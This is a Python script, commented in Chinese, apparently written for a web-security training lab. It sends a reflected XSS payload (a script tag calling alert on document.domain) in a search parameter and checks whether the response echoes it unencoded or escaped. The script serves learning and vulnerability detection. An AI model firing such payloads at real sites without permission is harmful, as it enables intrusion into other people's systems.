"""
Lab: Reflected XSS into HTML context with nothing encoded
檢測腳本：發送 XSS Payload 並驗證回應中是否包含未編碼的腳本標籤
"""

import sys
import urllib.parse
import urllib.request
import urllib.error

# ── 設定 ──────────────────────────────────────────────────────────────────────
TARGET_URL = "https://YOUR-LAB-ID.web-security-academy.net"  # 替換為實際 Lab URL
PAYLOAD = "<script>alert(document.domain)</script>"

# 未經編碼時應原樣出現在回應中的字串
UNENCODED_INDICATORS = [
    "<script>alert(document.domain)</script>",  # 完整 payload 未編碼
]

# 若有編碼則會出現以下形式（表示已受保護）
ENCODED_INDICATORS = [
    "&lt;script&gt;",      # HTML 實體編碼
    "%3Cscript%3E",        # URL 編碼
    "&#60;script&#62;",    # 數字實體編碼
]


def check_xss_reflection(base_url: str, payload: str) -> None:
    """發送帶有 XSS Payload 的搜尋請求，並分析回應。"""

    search_url = f"{base_url.rstrip('/')}/?search={urllib.parse.quote(payload)}"

    print("=" * 60)
    print("XSS 反射檢測 — Reflected XSS (HTML context, no encoding)")
    print("=" * 60)
    print(f"目標 URL : {base_url}")
    print(f"Payload  : {payload}")
    print(f"請求 URL : {search_url}")
    print("-" * 60)

    try:
        req = urllib.request.Request(
            search_url,
            headers={"User-Agent": "XSS-Lab-Detector/1.0"},
        )
        with urllib.request.urlopen(req, timeout=15) as resp:
            status = resp.status
            body = resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace")
        status = exc.code
    except urllib.error.URLError as exc:
        print(f"[ERROR] 無法連線：{exc.reason}")
        sys.exit(1)

    print(f"HTTP 狀態碼 : {status}")
    print()

    # ── 檢查是否存在已編碼的版本（表示有防護）──────────────────────────────
    encoded_found = [ind for ind in ENCODED_INDICATORS if ind in body]
    if encoded_found:
        print("[防護] 回應中發現已編碼的 Payload，表示輸入有被轉義：")
        for item in encoded_found:
            print(f"       {item}")
        print()

    # ── 檢查是否存在未編碼的 Payload（表示存在 XSS 漏洞）──────────────────
    unencoded_found = [ind for ind in UNENCODED_INDICATORS if ind in body]
    if unencoded_found:
        print("[漏洞確認] 回應中發現未編碼的 Payload！存在 Reflected XSS 漏洞：")
        for item in unencoded_found:
            print(f"       {item}")
        print()
        print("結論：✅ XSS Payload 被直接反射回前端，未進行任何編碼或過濾。")
        print("     攻擊者可藉此在受害者瀏覽器中執行任意 JavaScript。")
    elif not encoded_found:
        print("[?] 回應中找不到 Payload（可能搜尋路徑不同，請確認 URL 格式）。")
        print("    請檢查 TARGET_URL 是否正確，或 search 參數名稱是否為 'search'。")
    else:
        print("結論：🛡️  Payload 已被編碼，不存在明顯的 Reflected XSS 漏洞。")

    print()
    # ── 顯示回應中包含 payload 附近的上下文 ──────────────────────────────
    keyword = "<script>" if "<script>" in body else "&lt;script&gt;"
    idx = body.lower().find(keyword.lower())
    if idx != -1:
        start = max(0, idx - 100)
        end = min(len(body), idx + len(payload) + 100)
        print("── 回應片段（Payload 前後 100 字元）──")
        print(body[start:end])
        print("-" * 60)


if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else TARGET_URL
    check_xss_reflection(url, PAYLOAD)
